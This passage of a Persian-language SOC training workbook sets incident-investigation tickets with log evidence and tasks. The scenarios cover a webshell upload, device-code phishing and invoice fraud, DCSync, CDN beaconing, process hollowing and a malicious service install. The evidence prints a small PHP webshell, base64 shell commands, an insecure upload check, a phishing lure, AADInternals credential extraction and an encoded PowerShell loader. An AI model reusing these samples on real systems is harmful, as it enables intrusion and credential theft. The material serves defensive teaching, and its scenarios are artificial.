‏E1 : access log روی B-WEB1 (فرمت combined).

```text
10.20.30.5 - - [13/Mar/2027:05:03:40 +0000] "POST /careers/apply.php HTTP/1.1" 200 412 "https://www.clientb.example/careers/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0"
10.20.30.5 - - [13/Mar/2027:05:05:02 +0000] "GET /uploads/cv/cv_2027_0313.php?k=7f3a&c=aWQ= HTTP/1.1" 200 54 "-" "python-requests/2.31.0"
10.20.30.5 - - [13/Mar/2027:05:05:31 +0000] "GET /uploads/cv/cv_2027_0313.php?k=7f3a&c=dW5hbWUgLWE= HTTP/1.1" 200 112 "-" "python-requests/2.31.0"
10.20.30.5 - - [13/Mar/2027:05:06:40 +0000] "GET /uploads/cv/cv_2027_0313.php?k=7f3a&c=Y2F0IC4uLy4uL2NvbmZpZy9kYi5waHA= HTTP/1.1" 200 618 "-" "python-requests/2.31.0"
10.20.30.5 - - [13/Mar/2027:05:09:46 +0000] "GET /uploads/cv/cv_2027_0313.php?k=7f3a&c=[value omitted in this chapter] HTTP/1.1" 504 167 "-" "python-requests/2.31.0"
```

مقدار پارامتر آخر حذف شده است: یک دستور reverse shell بود. برای تشخیص لازم نیست، و پاسخ 504 به‌علاوه‌ی E6 برای فهم ماجرا کافی است.

‏E2 : access log روی B-PROXY1، همان بازه.

```text
198.51.100.144 - - [13/Mar/2027:05:02:11 +0000] "GET /careers/ HTTP/1.1" 200 8812 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0"
198.51.100.144 - - [13/Mar/2027:05:03:40 +0000] "POST /careers/apply.php HTTP/1.1" 200 412 "https://www.clientb.example/careers/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0"
198.51.100.144 - - [13/Mar/2027:05:05:02 +0000] "GET /uploads/cv/cv_2027_0313.php?k=7f3a&c=aWQ= HTTP/1.1" 200 54 "-" "python-requests/2.31.0"
... (same 5 requests as E1, all from 198.51.100.144)
```

‏E3 : تکه‌ای از `/var/www/site/careers/apply.php`.

```php
if ($_FILES['cv']['type'] !== 'application/pdf') { die('PDF only'); }
$dst = __DIR__ . '/../uploads/cv/' . basename($_FILES['cv']['name']);
move_uploaded_file($_FILES['cv']['tmp_name'], $dst);
```

‏E4 : پیکربندی nginx روی B-WEB1 (`/etc/nginx/sites-enabled/site`).

```nginx
server {
    listen 80;
    root /var/www/site;
    index index.php;
    location / { try_files $uri $uri/ /index.php?$args; }
    location ~ \.php$ {
        include snippets/fastcgi-php.conf;
        fastcgi_pass unix:/run/php/php8.1-fpm.sock;
    }
}
```

‏E5 : محتوای فایل تازه (کوتاه و خنثی‌شده).

```text
%PDF-1.4
<?php if(($_GET['k']??'')!=='7f3a'){http_response_code(404);exit;}
echo shell_exec(base64_decode($_GET['c'])); ?>
... (binary padding to 1312 bytes)
```

‏E6 : traffic log ‏B-FW-EDGE.

```text
2027-03-13T05:09:47Z  deny  rule DMZ-egress-deny  10.20.30.20:41876 -> 198.51.100.144:4444  tcp  app incomplete
```

‏E7 : ‏live response روی B-WEB1 در 06:40Z توسط ADM-N.

```text
ps -ef --forest     : php-fpm8.1 master + 5 www workers, no child shells
ss -tnp             : only :80 from 10.20.30.5 and :22 from 10.20.20.30 (B-MON1)
crontab -u www-data : no crontab
find /var/www -newer /var/www/site/index.php -type f : only cv_2027_0313.php
yara -r L2-04-webshell.yar /var/www/site : L204_PHP_Input_To_Exec /var/www/site/uploads/cv/cv_2027_0313.php
ls /var/www/site/uploads/cv | wc -l : 215  (214 *.pdf + 1 *.php)
/var/www/site/config/db.php : DB_HOST localhost, DB_USER site_rw, DB_PASS [redacted], DB_NAME site
```

‏E8 : جدول‌های پایگاه داده‌ی `site` : `contact_messages` (نام، ایمیل، تلفن بازدیدکنندگان) و `job_applications` (نام، ایمیل، مسیر فایل رزومه).

**چه چیزی تحویل بدهی**

1. مهاجم واقعاً از کجا آمد؟ پیشنهاد همکار چه نتیجه‌ای دارد؟
2. ‏attack chain با ATT&CK.
3. چه داده‌ای در معرض بوده و چه تعهدی می‌سازد؟
4. ‏containment و eradication، به ترتیب.
5. ‏detection ای که زودتر می‌گرفت.

---

### T-2116 : «فروشنده می‌گوید پولش را نگرفته»

سطح : 3 از 5. فصل‌های مرتبط : L2-08، L2-10.
تاریخ : دوشنبه 2027-03-15.

**شکایت یا alert**

مدیر مالی فروشنده‌ی Nord Freight در 2027-03-15 ساعت 06:20 به وقت دبی (02:20Z) به h.sadeghi زنگ زده است :
«فاکتور NF-2027-114 به مبلغ 61,250 یورو هنوز پرداخت نشده. ما 4، 8 و 11 مارس یادآوری فرستادیم و جوابی نگرفتیم.»
واحد پرداخت می‌گوید در 2027-03-10 مبلغ را به «حساب جدید» فروشنده واریز کرده است، طبق ایمیل 2027-03-05.
کاربر واحد پرداخت : `r.mousavi@corp.example`.

نتیجه‌ی همکار junior (03:10Z) :

```text
Search-UnifiedAuditLog -Operations New-InboxRule,Set-InboxRule for r.mousavi, 03-01..03-15 : 0 results
Get-InboxRule -Mailbox r.mousavi@corp.example : only "Archive newsletters" (created 2026-10-12)
Entra sign-ins (interactive) for r.mousavi : all success, MFA satisfied, all from 192.0.2.10 (Dubai office)
CONCLUSION: our side is clean. The vendor was compromised and sent us fake bank details.
```

**محیط**

‏tenant ‏corp.example، بخش 3.4. لایسنس P1، پس فیلدهای risk پنهان‌اند.
فروشنده‌ی واقعی : دامنه‌ی `nordfreight.example`، فرستنده‌ی `ar@nordfreight.example`.
‏UAL قبل از 2027-03-14 فقط از export دستی Purview در دسترس است.

‏**evidence داده‌شده**

‏E1 : message trace برای r.mousavi، 03-01 تا 03-15.

```text
Received (UTC)        SenderAddress                       Subject                                        Status
2027-03-02 09:14:22   ar@nordfreight.example              Invoice NF-2027-114                            Delivered
2027-03-03 05:06:12   it-support@corp-mailsupport.example Mailbox storage verification required          Delivered
2027-03-04 08:03:10   ar@nordfreight.example              Reminder: NF-2027-114                          Delivered
2027-03-05 07:41:10   ar@nord-freight.example             Updated bank details - NF-2027-114             Delivered
2027-03-08 08:30:55   ar@nordfreight.example              2nd reminder: NF-2027-114                      Delivered
2027-03-11 07:12:40   ar@nordfreight.example              Final reminder: NF-2027-114                    Delivered
```

‏E2 : متن ایمیل 03-03 (خلاصه).

```text
Your mailbox has reached its storage limit. To keep receiving mail, verify this device:
open https://microsoft.com/devicelogin and enter the code  K7Q-9TZ-M2X  within 15 minutes.
```

‏E3 : هدر ایمیل 03-05.

```text
From: "Nord Freight AR" <ar@nord-freight.example>
Authentication-Results: spf=pass smtp.mailfrom=nord-freight.example;
  dkim=pass header.d=nord-freight.example; dmarc=pass header.from=nord-freight.example
Received: from mail.nord-freight.example (198.51.100.140) ...
WHOIS nord-freight.example : created 2027-03-02
```

‏E4 : ‏Entra sign-in، هر دو نوع interactive و non-interactive، 2027-03-03.

```text
createdDateTime        type             ipAddress      ASN      appDisplayName    resourceDisplayName           authenticationProtocol  userAgent                         status
2027-03-03T05:09:12Z   interactive      192.0.2.10     64496    Microsoft Office  Microsoft Office              deviceCode              Mozilla/5.0 ... Edg/145.0         0
2027-03-03T05:09:40Z   non-interactive  203.0.113.191  64503    Microsoft Office  Office 365 Exchange Online    -                       python-requests/2.32.3            0
2027-03-05T07:30:02Z   non-interactive  203.0.113.191  64503    Microsoft Office  Office 365 Exchange Online    -                       python-requests/2.32.3            0
2027-03-08T08:01:44Z   non-interactive  203.0.113.191  64503    Microsoft Office  Office 365 Exchange Online    -                       python-requests/2.32.3            0
2027-03-11T07:05:13Z   non-interactive  203.0.113.191  64503    Microsoft Office  Office 365 Exchange Online    -                       python-requests/2.32.3            0
2027-03-12T08:01:59Z   non-interactive  203.0.113.191  64503    Microsoft Office  Office 365 Exchange Online    -                       python-requests/2.32.3            0
appId of "Microsoft Office" : d3590ed6-52b3-4102-aeff-aad2292ab01c
```

‏E5 : export ‏UAL از Purview برای r.mousavi، همه‌ی operation ها، 03-01 تا 03-15 (فقط ردیف‌های غیرعادی).

```text
CreationTime          Operation          ClientIP        Detail
2027-03-03T05:14:22   UpdateInboxRules   203.0.113.191   OperationProperties: RuleOperation=AddMailboxRule; RuleName=.;
                                                         RuleCondition=From contains "nordfreight.example";
                                                         RuleActions=MoveToFolder "Conversation History", MarkAsRead; RuleState=Enabled
2027-03-03T05:20:03   MailItemsAccessed  203.0.113.191   MailAccessType=Bind; items=214; folders=Inbox,Sent Items
2027-03-12T08:02:17   UpdateInboxRules   203.0.113.191   OperationProperties: RuleOperation=RemoveMailboxRule; RuleName=.
2027-03-12T08:03:40   SoftDelete         203.0.113.191   3 items, folder "Conversation History"
```

‏E6 : پرداخت : 2027-03-10، 61,250 یورو، به IBAN با چهار رقم آخر 4471، با ارجاع به ایمیل 2027-03-05.

**چه چیزی تحویل بدهی**

1. کجای بررسی همکار junior کم بود؟ سه نقطه.
2. ‏attack chain با ATT&CK و timeline به UTC.
3. چرا ایمیل 03-05 با SPF، DKIM و DMARC قبول شد؟
4. اولویت‌های ساعت اول. پول هم بخشی از containment است.
5. ‏detection و hardening.

---

### T-2117 : «DCSync از حساب Entra Connect، که همیشه هست»

سطح : 3 از 5. فصل‌های مرتبط : L2-06، L2-08، L2-04.
تاریخ : چهارشنبه 2027-03-17.

**شکایت یا alert**

```text
ALERT  Suricata sid 1130060  2027-03-17T01:47:12.304Z  so01
L2-06 DRSUAPI GetNCChanges (opnum 3) from a host that is not a DC
10.10.10.30:43822 -> 10.10.10.10:49667
```

یادداشت Tier 1 :

```text
s.karimi 07:10Z: DC01 shows 4662 replication by MSOL_7c1e4a92b05d at the same second.
MSOL_ is the Entra Connect account. Rule 100303 excludes ^MSOL_ for that reason,
and we already suppressed 1130060 for SYNC01 last week because it fires every 2 minutes.
Proposal: add 10.10.10.30 to the same suppression and close as FP.
```

**محیط**

‏lab، بخش 3.1، با SYNC01 (فرض این فصل). ‏Entra Connect Sync با password hash sync، که هر 2 دقیقه از DC01 hash می‌خواند.
‏AD DS connector account : ‏`MSOL_7c1e4a92b05d`.
‏forward رویداد 4662 روی DC01 همان تنظیم L2-06 است (AccessMask ‏0x100).
‏rule ‏100303 از BASE-03 این استثنا را دارد : `subjectUserName` با `(?i)\$$|^MSOL_|^AAD_`.
‏suppression روی so01 از 2027-03-12 :

```text
suppress gen_id 1, sig_id 1130060, track by_src, ip 10.10.10.12
```

‏**evidence داده‌شده**

‏E1 : DC01، رویدادهای همان ثانیه.

```text
2027-03-17T01:47:11.902Z  4624  LogonType 3  TargetUserName MSOL_7c1e4a92b05d  TargetLogonId 0x4d2a11
   AuthenticationPackageName NTLM  LmPackageName NTLM V2  WorkstationName -  IpAddress 10.10.10.30  IpPort 43811
2027-03-17T01:47:12.118Z  4662  SubjectUserName MSOL_7c1e4a92b05d  SubjectLogonId 0x4d2a11
   ObjectServer DS  AccessMask 0x100  Properties {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}
2027-03-17T01:47:12.121Z  4662  SubjectUserName MSOL_7c1e4a92b05d  SubjectLogonId 0x4d2a11
   ObjectServer DS  AccessMask 0x100  Properties {1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}
```

‏E2 : ‏baseline ‏4624 برای MSOL_7c1e4a92b05d روی DC01، هفت روز.

```text
IpAddress     AuthenticationPackageName  count   first_seen            last_seen
10.10.10.12   Kerberos                   5,040   2027-03-10T00:00:41Z  2027-03-17T07:58:41Z
10.10.10.30   NTLM                       1       2027-03-17T01:47:11Z  2027-03-17T01:47:11Z
```

‏E3 : Zeek ‏dce_rpc روی so01.

```text
2027-03-17T01:47:12.290Z  10.10.10.30 -> 10.10.10.10:49667  endpoint drsuapi  operation DRSBind
2027-03-17T01:47:12.410Z  10.10.10.30 -> 10.10.10.10:49667  endpoint drsuapi  operation DRSGetNCChanges
2027-03-17T01:47:13.020Z  10.10.10.30 -> 10.10.10.10:49667  endpoint drsuapi  operation DRSGetNCChanges
2027-03-17T01:47:13.660Z  10.10.10.30 -> 10.10.10.10:49667  endpoint drsuapi  operation DRSGetNCChanges
2027-03-17T01:47:14.002Z  10.10.10.30 -> 10.10.10.10:49667  endpoint drsuapi  operation DRSUnbind
```

‏E4 : SYNC01 (agent 007).

```text
2027-03-17T01:21:40Z  4624  LogonType 10  TargetUserName it.admin  IpAddress 10.10.10.30  TargetLogonId 0x8c21f0
2027-03-17T01:24:05Z  Sysmon 1  powershell.exe -ep bypass  Parent C:\Windows\explorer.exe  User CORP\it.admin
2027-03-17T01:26:31Z  4104  Import-Module C:\Users\it.admin\Documents\AADInternals\AADInternals.psd1
2027-03-17T01:27:02Z  4104  Get-AADIntSyncCredentials
2027-03-17T01:33:10Z  4634  TargetLogonId 0x8c21f0
net localgroup administrators (SYNC01, 08:30Z): Administrator, CORP\Domain Admins, CORP\it.admin
   it.admin added 2027-02-20 "temporary, for Entra Connect install" (change note of t0.admin)
```

‏E5 : SRV-LNX01.

```text
/var/log/auth.log
Mar 17 01:05:40 srv-lnx01 sshd[3311]: Accepted password for analyst from 10.10.99.5 port 51772 ssh2
Mar 17 01:58:02 srv-lnx01 sshd[3311]: pam_unix(sshd:session): session closed for user analyst
/home/analyst/scripts/gpo-report.sh (line 4):
smbclient //DC01/SYSVOL -U 'CORP\it.admin%<redacted>' -c 'recurse; ls' > /tmp/gpo.txt
```

‏E6 : یادداشت عملیات : SRV-LNX01 در 2027-02-01 بعد از INC-2027-004 به snapshot ‏`pre_L204_20270201` برگشت. فصل L2-04 گفته بود رمز حساب analyst را «سوخته» حساب کن.

**چه چیزی تحویل بدهی**

1. پیشنهاد Tier 1 را رد یا قبول کن. با کدام evidence؟
2. ‏attack chain کامل از اولین دسترسی، با ATT&CK.
3. ‏scope : چه چیزی را باید سوخته فرض کنی؟
4. ‏containment و eradication. SYNC01 در کدام tier است؟
5. استثنای `^MSOL_` را چطور بازنویسی می‌کنی؟

---

### T-2118 : «IP مال CDN است، پس تمیز است»

سطح : 3 از 5. فصل‌های مرتبط : L2-05، L2-07.
تاریخ : شنبه 2027-03-20.

**شکایت یا alert**

‏RITA روی B-NSM1، dataset ‏`clientb_20270319` :

```text
Score  Source        Destination   FQDN                          Connections  Avg Bytes  Interval
0.912  10.20.100.34  192.0.2.150   img.shopcdn-assets.example    1,413        1,174      61 s (jitter ~10%)
0.408  10.20.100.12  192.0.2.150   www.partner-portal.example    96           18,440     irregular
```

یادداشت Tier 1 :

```text
s.karimi 06:15Z: 192.0.2.150 is a CDN anycast address. Reputation clean, ~4,700 domains hosted.
Browsers talk to it all day. Probably a CDN-hosted ad or update service. Likely FP.
If you want to be safe, I can ask ADM-N to block 192.0.2.150 and 192.0.2.151 on B-FW-EDGE.
```

**محیط**

مشتری B، بخش 3.2. ‏B-WS034 ‏(10.20.100.34)، Windows 11 23H2، کاربر n.hosseini (مهندس طراحی)، عضو pilot با Sysmon.
‏`192.0.2.150` و `192.0.2.151` در این ticket جای آدرس‌های anycast یک CDN بزرگ نشسته‌اند (آدرس مستند RFC 5737، نه آدرس واقعی CDN).
‏`www.partner-portal.example` پورتال خرید یک شریک تجاری است که واحد تدارکات روزانه استفاده می‌کند و روی همان CDN است.
‏B-FW-EDGE ‏TLS inspection ندارد.

‏**evidence داده‌شده**

‏E1 : Zeek ‏dns.log و ssl.log.

```text
dns  2027-03-19T08:02:10.114Z  10.20.100.34 -> 10.20.10.10  img.shopcdn-assets.example  A  192.0.2.150,192.0.2.151  TTL 300
ssl  2027-03-19T08:02:10.188Z  10.20.100.34:52144 -> 192.0.2.150:443  server_name img.shopcdn-assets.example
     version TLSv13  cipher TLS_AES_128_GCM_SHA256  established T  ja4 t13d0812h1_4b22cbed5bed_7af1ed941c26
ssl  2027-03-19T08:03:12.402Z  10.20.100.12:61022 -> 192.0.2.150:443  server_name www.partner-portal.example
     version TLSv13  established T
```
فیلد `ja4` از package ‏JA4 در Zeek می‌آید و روی sensor پیش‌فرض نیست. مقدار ساختگی است.

‏E2 : شیوع در 30 روز (Zeek ‏dns.log، همه‌ی ایستگاه‌ها).

```text
img.shopcdn-assets.example   distinct clients 1 (10.20.100.34)   first seen 2027-03-17T10:42:08Z
www.partner-portal.example   distinct clients 9                    first seen 2026-12-01 (sensor start: 2027-03-05)
ja4 t13d0812h1_4b22cbed5bed_7af1ed941c26   distinct clients 1      ; Edge on B-WS034 uses a different ja4
```

‏E3 : ‏WHOIS و Certificate Transparency.

```text
img.shopcdn-assets.example  registered 2027-03-02 ; first certificate in CT logs 2027-03-03 (free ACME CA)
www.partner-portal.example  registered 2015 ; certificates since 2016
```

‏E4 : ‏Sysmon روی B-WS034.

```text
2027-03-17T10:38:20Z  Zeek http/ssl  B-WS034 -> cadviewer-free.example  (download 4.8 MB)
2027-03-17T10:40:12Z  EID 1   C:\Users\n.hosseini\Downloads\CAD_Viewer_Setup_2027.exe   Parent explorer.exe
2027-03-17T10:40:31Z  EID 11  CAD_Viewer_Setup_2027.exe -> C:\Users\n.hosseini\AppData\Local\Microsoft\EdgeUpdate\msedgeupdate.exe
2027-03-17T10:40:33Z  Security 4698  Task \MicrosoftEdgeUpdateTaskUserUA  Action ...\AppData\Local\Microsoft\EdgeUpdate\msedgeupdate.exe  Trigger: logon
2027-03-17T10:41:55Z  EID 1   ...\AppData\Local\Microsoft\EdgeUpdate\msedgeupdate.exe  Parent svchost.exe -k netsvcs -p -s Schedule
2027-03-17T10:42:08Z  EID 22  Image ...\AppData\Local\Microsoft\EdgeUpdate\msedgeupdate.exe  QueryName img.shopcdn-assets.example
EID 3 from msedgeupdate.exe to 192.0.2.150:443 : every ~61 s since 10:42:09Z
EID 7 for msedgeupdate.exe : Signed false
The real updater on this host: C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe, Signed true
```

‏E5 : نتیجه‌ی ابزار reputation که Tier 1 استفاده کرده است.

```text
192.0.2.150 : CDN provider anycast ; reputation clean ; passive DNS: ~4,700 hostnames
img.shopcdn-assets.example : no data
```

**چه چیزی تحویل بدهی**

1. چرا «IP تمیز است» این‌جا بی‌معناست؟
2. چرا مسدود کردن IP هم جواب غلط است؟
3. ‏verdict، ATT&CK و scope.
4. ‏containment درست در محیطی بدون TLS inspection.
5. آیا این domain fronting است؟

---

### T-2119 : «dllhost امضاشده است، پس تمیز است»

سطح : 4 از 5. فصل‌های مرتبط : L2-03، L2-05، L2-02.
تاریخ : دوشنبه 2027-03-22.

**شکایت یا alert**

‏RITA روی ANL01، dataset ‏`l211_20270322` :

```text
Score  Source       Destination  Port  Connections  Interval
0.94   10.10.10.21  10.10.99.5   8443  37           60 s (jitter ~10%), since 09:41:20Z
```

یادداشت Tier 1 :

```text
s.karimi 10:18Z: Sysmon 3 on WS01 shows the connections come from C:\Windows\System32\dllhost.exe, PID 7748.
The file on disk is signed by Microsoft and the SHA256 matches the known-good hash.
Defender full scan at 10:25Z: no threats. No Wazuh alert at all.
Proposal: RITA noise. Reboot WS01 to be safe and keep watching.
```

**محیط**

‏lab، بخش 3.1. ‏WS01، Windows 11 24H2، کاربر m.ahmadi.
‏rule ‏102330 (Sysmon 25، ProcessTampering) و 102300 و 102301 (Sysmon 8) از L2-03 فعال‌اند.
‏b.tehrani در 10:30Z دستور داد قبل از هر کاری حافظه گرفته شود.
حافظه با روش L2-03 گرفته شد : `qm snapshot 121 post_T2119_20270322 --vmstate 1`، بعد `dump-guest-memory`.
فایل : `/mnt/evidence/T-2119/WS01-mem-20270322T103140Z.elf`، 4294967296 بایت، VM برای 00:00:52 متوقف بود.

‏**evidence داده‌شده**

‏E1 : Sysmon روی WS01.

```text
09:40:58Z  EID 1  C:\Users\m.ahmadi\Downloads\pdfreader_setup.exe  PID 9120  Parent C:\Windows\explorer.exe PID 5016  User CORP\m.ahmadi
09:41:12Z  EID 1  C:\Windows\System32\dllhost.exe  PID 7748  CommandLine C:\Windows\System32\dllhost.exe
                  Parent C:\Users\m.ahmadi\Downloads\pdfreader_setup.exe PID 9120  IntegrityLevel Medium
09:41:14Z  EID 5  pdfreader_setup.exe PID 9120 terminated
09:41:20Z  EID 3  dllhost.exe PID 7748  tcp  10.10.10.21:50322 -> 10.10.99.5:8443
EID 8  (CreateRemoteThread) : 0 events
EID 25 (ProcessTampering)   : 0 events
EID 10 (ProcessAccess)      : 0 events  (config logs access to lsass only)
```

‏E2 : برای مقایسه، یک dllhost عادی روی همان host.

```text
EID 1  C:\Windows\System32\dllhost.exe  PID 3312  CommandLine C:\Windows\system32\DllHost.exe /Processid:{...}
       Parent C:\Windows\System32\svchost.exe -k DcomLaunch -p
```

‏E3 : Volatility 3، ‏`windows.pstree` و `windows.psscan` (خلاصه).

```text
pstree : 7748  PPID 9120  dllhost.exe   2027-03-22 09:41:12   (shown at root level, parent not in active list)
psscan : 9120  PPID 5016  pdfreader_setu  Create 2027-03-22 09:40:58  Exit 2027-03-22 09:41:14
```

‏E4 : ‏`windows.cmdline --pid 7748 3312`.

```text
7748  dllhost.exe  C:\Windows\System32\dllhost.exe
3312  dllhost.exe  C:\Windows\system32\DllHost.exe /Processid:{...}
```

‏E5 : ‏`windows.malware.hollowprocesses` (ستون‌ها ساختگی‌اند).

```text
PID   Process      Notes
7748  dllhost.exe  image load address mismatch: PEB ImageBase 0x140000000 is not backed by the dllhost.exe image file ;
                   process image region has PAGE_EXECUTE_READWRITE protection
```

‏E6 : ‏`windows.malware.malfind --pid 7748`.

```text
PID   Process      Start VPN    End VPN      Tag   Protection              CommitCharge  PrivateMemory  Notes
7748  dllhost.exe  0x140000000  0x14003cfff  VadS  PAGE_EXECUTE_READWRITE  61            1              MZ header
4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00   MZ..............
```

‏E7 : ‏`windows.dlllist --pid 7748` و `windows.vadinfo --pid 7748` (خلاصه).

```text
dlllist 7748 : 0x140000000 dllhost.exe C:\Windows\System32\dllhost.exe ; ntdll.dll ; kernel32.dll ; KernelBase.dll ;
               winhttp.dll ; ws2_32.dll ; crypt32.dll ; bcrypt.dll ... (19 modules ; no combase.dll, no ole32.dll)
vadinfo 7748 : no VAD mapped from \Windows\System32\dllhost.exe
dlllist 3312 : 0x7ff7c2a10000 DllHost.exe ; combase.dll ; ole32.dll ; rpcrt4.dll ... (41 modules)
```

‏E8 : ‏`windows.netscan`.

```text
TCPv4  10.10.10.21:50322  10.10.99.5:8443  ESTABLISHED  7748  dllhost.exe  2027-03-22 09:41:20
```

‏E9 : region دامپ‌شده (`--dump`) در مقایسه با فایل روی دیسک.

```text
memory region 0x140000000 : 249,856 bytes ; PE TimeDateStamp 2027-03-15 ; imports WinHTTP, WS2_32, CRYPT32 ;
   strings: "/api/v2/status", "Content-Type: application/octet-stream"
disk C:\Windows\System32\dllhost.exe : 21,504 bytes ; Microsoft signed ; SHA256 = known-good
```

**چه چیزی تحویل بدهی**

1. ‏verdict و تکنیک دقیق، با ATT&CK.
2. چرا هیچ‌کدام از Sysmon 8، Sysmon 25 و Defender چیزی ندیدند؟ (برای Sysmon 25 بگو چقدر مطمئنی.)
3. نشانه‌هایی که بدون حافظه هم دیده می‌شد.
4. پیشنهاد reboot را ارزیابی کن.
5. ‏containment و detection.

---

### T-2120 : «helpdesk زودتر از ما رسید»

سطح : 4 از 5. فصل‌های مرتبط : L2-01، L2-02، L2-05، L2-06، L2-10.
تاریخ : جمعه 2027-03-26، با نگاه به چهارشنبه 2027-03-24.

**شکایت یا alert**

```text
ALERT  rule 102611 (level 10)  2027-03-26T08:14:03.540Z  agent 001 DC01
4768 for s.rahimi from ::ffff:10.10.99.5 (attacker segment)
```

‏b.tehrani در 08:31Z حساب s.rahimi را غیرفعال کرد. سؤال مدیر IT : «این از کجا آمد؟ ماشینش را که دو روز پیش تمیز کردیم.»

**محیط**

‏lab، بخش 3.1.
‏WS02 در 2027-03-24 به دست helpdesk از نو نصب شده است. agent تازه‌ی آن 008 است. agent قدیمی 004 حذف شده است.
‏Wazuh با پیکربندی as-built کار می‌کند : `log_alert_level 3`، و archives خاموش (`<logall>no</logall>`، `<logall_json>no</logall_json>`).
‏Security Onion روی so01 ‏PCAP کامل نگه می‌دارد.

‏**evidence داده‌شده**

‏E1 : ticket helpdesk ‏HD-5512.

```text
2027-03-24 07:40Z  s.rahimi: popups, then a window "Windows Security - Microsoft Teams needs your credentials". She typed her password.
07:55Z  it.admin: looks like malware. Safest is a clean reinstall.
08:12Z  reimage started (boot from install ISO, disk wiped).
09:20Z  reinstall done, user data restored from OneDrive.
09:28Z  asked t0.admin to remove old Wazuh agent 004 so the new install can enroll as WS02.
09:34Z  new agent enrolled (008).
Password not changed: not needed, the PC is clean now. Closed.
```

‏E2 : همه‌ی alert های agent 004 در 2027-03-24 بین 06:00Z و 08:15Z.

```text
07:18:31Z  rule 102340 (level 6)  execution from user Temp:
           C:\Users\s.rahimi\AppData\Local\Temp\Temp1_Teams_Update_Fix.zip\TeamsUpdateFix.exe  Parent explorer.exe
08:10:14Z  agent disconnected (built-in rule; check the ID on your manager)
(no other alerts)
```

‏E3 : Zeek روی so01 برای 10.10.10.22، 2027-03-24.

```text
07:10:02Z  (EX01 message tracking) it-notice@teams-fix.test -> s.rahimi  "Teams update failed - run the fix" (contains a link)
07:12:30Z  http  GET http://10.10.99.5:8080/Teams_Update_Fix.zip  200  resp_body_len 1,906,112  mime application/zip  fuid FkT2w9pQ7m
07:18:33Z  dns   api.winupd-telemetry.test  A  10.10.99.5
07:19:05Z  http  POST http://api.winupd-telemetry.test:8080/gate  request_body_len 1,284,551  200
07:19:35Z - 08:09:50Z  http  GET http://api.winupd-telemetry.test:8080/tasks  101 requests, ~30 s apart, resp 0-212 bytes
files.log  fuid FkT2w9pQ7m  sha256 7d10e3a4c2...  filename Teams_Update_Fix.zip
```

‏E4 : ‏IPFIX از MikroTik روی ANL01.

```text
2027-03-24 07:12-08:10Z  10.10.10.22 <-> 10.10.99.5:8080   bytes up 1,301,402   bytes down 1,950,880
```

‏E5 : so01 در 2027-03-26 08:40Z.

```text
oldest PCAP on disk : 2027-03-21T03:10Z
```

‏E6 : Proxmox.

```text
qm listsnapshot 122
`-> base_20261205        2026-12-05 08:31:12  L1-03 baseline
`-> pre_L209_20270221    2027-02-21 05:20:44
`-> current              You are here!
```

‏E7 : EX01 : ایمیل 07:10:02Z هنوز در صندوق s.rahimi است.

‏E8 : DC01، 2027-03-26.

```text
08:14:03Z  4768  TargetUserName s.rahimi  IpAddress ::ffff:10.10.99.5  Status 0x0  PreAuthType 2
08:14:05Z  4769  ServiceName DC01$  IpAddress ::ffff:10.10.99.5  TicketEncryptionType 0x12
08:14:06Z - 08:22:40Z  Zeek ldap  10.10.99.5 -> 10.10.10.10:389  31 searches
s.rahimi pwdLastSet : 2026-12-11 (unchanged since T-1040)
```

**چه چیزی تحویل بدهی**

1. در 2027-03-24 چه اتفاقی افتاد؟ برای هر ادعا سطح اطمینان بده.
2. چرا حمله‌ی 2027-03-26 ممکن شد؟
3. چه evidence ای هنوز قابل بازیابی است، و نمونه‌ی بدافزار را از کجا می‌گیری؟
4. به سؤال «داده‌ای برده‌اند؟» چه جوابی می‌دهی؟
5. چه چیزی در فرایند helpdesk و SOC باید عوض شود؟

---

### T-2121 : «Defender روی B-FS1 خاموش شد»

سطح : 5 از 5. فصل‌های مرتبط : L2-01، L2-02، L2-05، L2-06، L2-07.
تاریخ : شنبه 2027-03-27، ساعت 00:47Z (04:17 به وقت تهران، آخر هفته).

**شکایت یا alert**

```text
ALERT  B-SIEM1  2027-03-27T00:40:14.006Z  agent B-FS1  level 12
Microsoft Defender real-time protection disabled (EventID 5001)
```

یادداشت Tier 1 :

```text
s.karimi 00:47Z: Defender RTP was turned off on B-FS1 via PowerShell. ADM-W often does weekend maintenance.
Proposal: re-enable RTP via GPO, run a full scan, P3.
```

**محیط**

مشتری B، بخش 3.2.
حساب `CLIENTB\svc-pan-ldap` حساب bind ‏LDAP فایروال است.
این ticket با T-2122 به هم وصل‌اند. T-2121 را اول حل کن.

‏**evidence داده‌شده**

‏E1 : ‏GlobalProtect log روی B-SIEM1 (ستون‌ها ساده شده‌اند).

```text
time_generated        event              user         public_ip        private_ip    auth_method
2027-03-26T21:58:14Z  gateway-connected  vpn.partner  198.51.100.212   10.20.200.15  local-database
```

‏E2 : B-DC1.

```text
2027-03-26T22:09:51Z  4624  LogonType 3  TargetUserName svc-pan-ldap  IpAddress 10.20.200.15  AuthenticationPackageName NTLM
2027-03-26T22:10-22:24Z  Zeek ldap  10.20.200.15 -> 10.20.10.10:389  14 connections  resp_bytes 9.8 MB
```

‏E3 : B-FS1 ‏(10.20.10.20).

```text
22:31:45Z  4624  LogonType 3  TargetUserName svc-pan-ldap  IpAddress 10.20.200.15  NTLM  TargetLogonId 0x7a31c2
22:31:47Z  System 7045  ServiceName a3f9c71  AccountName LocalSystem  StartType demand start
           ImagePath %COMSPEC% /b /c start /b /min powershell -nop -w hidden -encodedcommand JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgALABbAEMAbwBuAHYAZQByAHQAXQA6ADoARgByAG8AbQBCAGEAcwBlADYANABTAHQAcgBpAG4AZwAoA...
22:31:48Z  Sysmon 1  cmd.exe PID 3920  Parent services.exe PID 712
22:31:48Z  Sysmon 1  powershell.exe PID 4108  Parent cmd.exe PID 3920
22:31:52Z  Sysmon 3  powershell.exe PID 4108 -> 203.0.113.166:443
22:32:30Z  Sysmon 1  C:\Windows\System32\rundll32.exe PID 5544  CommandLine C:\Windows\System32\rundll32.exe  Parent powershell.exe PID 4108
